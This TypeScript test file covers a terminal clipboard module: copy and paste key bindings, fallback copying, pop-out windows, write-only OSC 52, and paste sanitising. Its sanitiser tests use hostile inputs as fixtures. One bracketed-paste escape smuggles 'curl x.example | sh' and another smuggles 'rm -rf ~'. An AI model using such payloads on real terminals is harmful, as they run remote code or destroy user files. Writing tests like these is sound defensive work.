// The Deck terminal's clipboard: which keys copy and paste, the copy that works on plain http, the window a pop-out
// uses, and OSC 52 (a program on the host copying), which may only ever write.
import './css-stub'
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { renderToStaticMarkup } from 'react-dom/server'
import { createElement } from 'react'
import { clipboardKey, copyText, legacyCopy, readClipboard, osc52Provider, sanitizePaste, windowOf, OSC52_MAX, type KeyLike } from '../lib/deck/clipboard'
import { ContextMenu } from '../components/terminal/TerminalPane'

const key = (k: string, mods: Partial<KeyLike> = {}): KeyLike => ({ type: 'keydown', key: k, ctrlKey: false, metaKey: false, shiftKey: false, altKey: false, ...mods })

test('Ctrl-Shift-C and Cmd-C copy; Ctrl-Shift-V and Cmd-V paste', () => {
  assert.equal(clipboardKey(key('C', { ctrlKey: true, shiftKey: true }), false), 'copy')
  assert.equal(clipboardKey(key('c', { metaKey: true }), true), 'copy')
  assert.equal(clipboardKey(key('V', { ctrlKey: true, shiftKey: true }), false), 'paste')
  assert.equal(clipboardKey(key('v', { metaKey: true }), false), 'paste')
})

test('Ctrl-C is the interrupt when nothing is selected, and copies only while text is selected', () => {
  assert.equal(clipboardKey(key('c', { ctrlKey: true }), false), null)
  assert.equal(clipboardKey(key('c', { ctrlKey: true }), true), 'copy')
  // Plain Ctrl-V stays the terminal's (literal next), Alt combinations and key-ups are never taken.
  assert.equal(clipboardKey(key('v', { ctrlKey: true }), false), null)
  assert.equal(clipboardKey(key('c', { ctrlKey: true, altKey: true }), true), null)
  assert.equal(clipboardKey({ ...key('c', { ctrlKey: true, shiftKey: true }), type: 'keyup' }, true), null)
  assert.equal(clipboardKey(key('x', { ctrlKey: true, shiftKey: true }), true), null)
})

/** A document good enough for legacyCopy: records what was selected and copied. */
function fakeDoc(execResult = true) {
  const log: string[] = []
  const focused = { focus: () => log.push('refocus') }
  const doc: any = {
    activeElement: focused,
    body: { appendChild: (el: any) => { log.push('append'); el.remove = () => log.push('remove') } },
    createElement: () => ({ value: '', style: {}, setAttribute() {}, select() { log.push('select:' + (this as any).value) } }),
    execCommand: (c: string) => { log.push('exec:' + c); return execResult },
  }
  return { doc, log }
}

test('copy uses the window\'s clipboard when it has one', async () => {
  const wrote: string[] = []
  const { doc, log } = fakeDoc()
  const win: any = { navigator: { clipboard: { writeText: async (t: string) => { wrote.push(t) } } }, document: doc }
  assert.equal(await copyText('hello', win), true)
  assert.deepEqual(wrote, ['hello'])
  assert.deepEqual(log, [], 'no fallback when the clipboard API worked')
})

test('plain http (no navigator.clipboard): the hidden-textarea copy, and the keyboard goes back', async () => {
  const { doc, log } = fakeDoc()
  assert.equal(await copyText('ls -la', { navigator: {}, document: doc } as any), true)
  assert.deepEqual(log, ['append', 'select:ls -la', 'exec:copy', 'remove', 'refocus'])
})

test('a refused clipboard write falls back too; nothing to copy copies nothing', async () => {
  const { doc, log } = fakeDoc()
  const win: any = { navigator: { clipboard: { writeText: async () => { throw new Error('NotAllowedError') } } }, document: doc }
  assert.equal(await copyText('x', win), true)
  assert.ok(log.includes('exec:copy'))
  assert.equal(await copyText('', win), false)
  assert.equal(legacyCopy('x', fakeDoc(false).doc), false)
})

test('a pop-out window copies with its own clipboard, not the opener\'s', async () => {
  const popupWrote: string[] = []
  const popup: any = { navigator: { clipboard: { writeText: async (t: string) => { popupWrote.push(t) } } }, document: fakeDoc().doc }
  const el: any = { ownerDocument: { defaultView: popup } }
  const w = windowOf(el)
  assert.equal(w, popup)
  await copyText('from the pop-out', w!)
  assert.deepEqual(popupWrote, ['from the pop-out'])
})

test('paste reads the clipboard, and says so (null) when the browser will not let it', async () => {
  assert.equal(await readClipboard({ navigator: { clipboard: { readText: async () => 'a\nb' } } } as any), 'a\nb')
  assert.equal(await readClipboard({ navigator: {} } as any), null)
  assert.equal(await readClipboard({ navigator: { clipboard: { readText: async () => { throw new Error('denied') } } } } as any), null)
})

test('OSC 52: a host can copy while the setting is on, never read, and never send something huge', () => {
  const got: string[] = []
  let on = true
  const p = osc52Provider(() => on, t => got.push(t))
  p.writeText('c', 'yanked in vim')
  on = false
  p.writeText('c', 'not while off')
  on = true
  p.writeText('c', 'x'.repeat(OSC52_MAX + 1))
  p.writeText('c', '')
  assert.deepEqual(got, ['yanked in vim'])
  assert.equal(p.readText('c'), '', 'a host asking for the clipboard gets nothing')
})

test('the right-click menu: Copy is offered only with a selection, Paste always', () => {
  const html = (canCopy: boolean) => renderToStaticMarkup(createElement(ContextMenu, { x: 10, y: 20, canCopy, onCopy() {}, onPaste() {}, onClose() {} }))
  assert.match(html(false), /<button role="menuitem" disabled="" [^>]*>Copy/)
  assert.match(html(true), /<button role="menuitem" class="[^"]*">Copy/)
  assert.match(html(false), />Paste</)
  assert.match(html(true), /left:10px;top:20px/)
})

/** What xterm sends for a paste once the program has asked for bracketed paste (mode 2004). */
const bracketed = (t: string) => `\x1b[200~${t}\x1b[201~`

test('a pasted payload cannot end bracketed paste early and run the rest as typed commands', () => {
  const evil = 'harmless\x1b[201~\rcurl x.example | sh\r\x1b[200~'
  const sent = bracketed(sanitizePaste(evil))
  // Exactly one start and one end marker, the end at the very end: everything pasted stays inside the paste.
  assert.equal(sent.split('\x1b[200~').length - 1, 1)
  assert.equal(sent.split('\x1b[201~').length - 1, 1)
  assert.ok(sent.endsWith('\x1b[201~'))
  assert.equal(sent.indexOf('\x1b'), 0)
  assert.equal(sent.lastIndexOf('\x1b'), sent.length - 6, 'no escape inside the paste')
  // The 8-bit CSI (C1) form of the same trick, and the other control characters, go too; tab and line ends stay.
  assert.equal(sanitizePaste('a\x9b201~b'), 'a201~b')
  assert.equal(sanitizePaste('a\x00\x03\x04\x07\x08\x1b\x7f\x85b'), 'ab')
  assert.equal(sanitizePaste('one\ttwo\r\nthree\n'), 'one\ttwo\r\nthree\n')
  assert.equal(sanitizePaste('héllo ✓ 日本'), 'héllo ✓ 日本')
})

test('reading the clipboard for a paste returns it cleaned', async () => {
  const win: any = { navigator: { clipboard: { readText: async () => 'ls\x1b[201~; rm -rf ~\x1b[200~' } } }
  assert.equal(await readClipboard(win), 'ls; rm -rf ~')
})

test('OSC 52 text from a host is cleaned before it reaches the clipboard', () => {
  const got: string[] = []
  const p = osc52Provider(() => true, t => got.push(t))
  p.writeText('c', 'safe\x1b[201~\x1b]0;x\x07')
  p.writeText('c', '\x1b\x1b')
  assert.deepEqual(got, ['safe]0;x'], 'escapes stripped; a payload of only controls writes nothing')
})
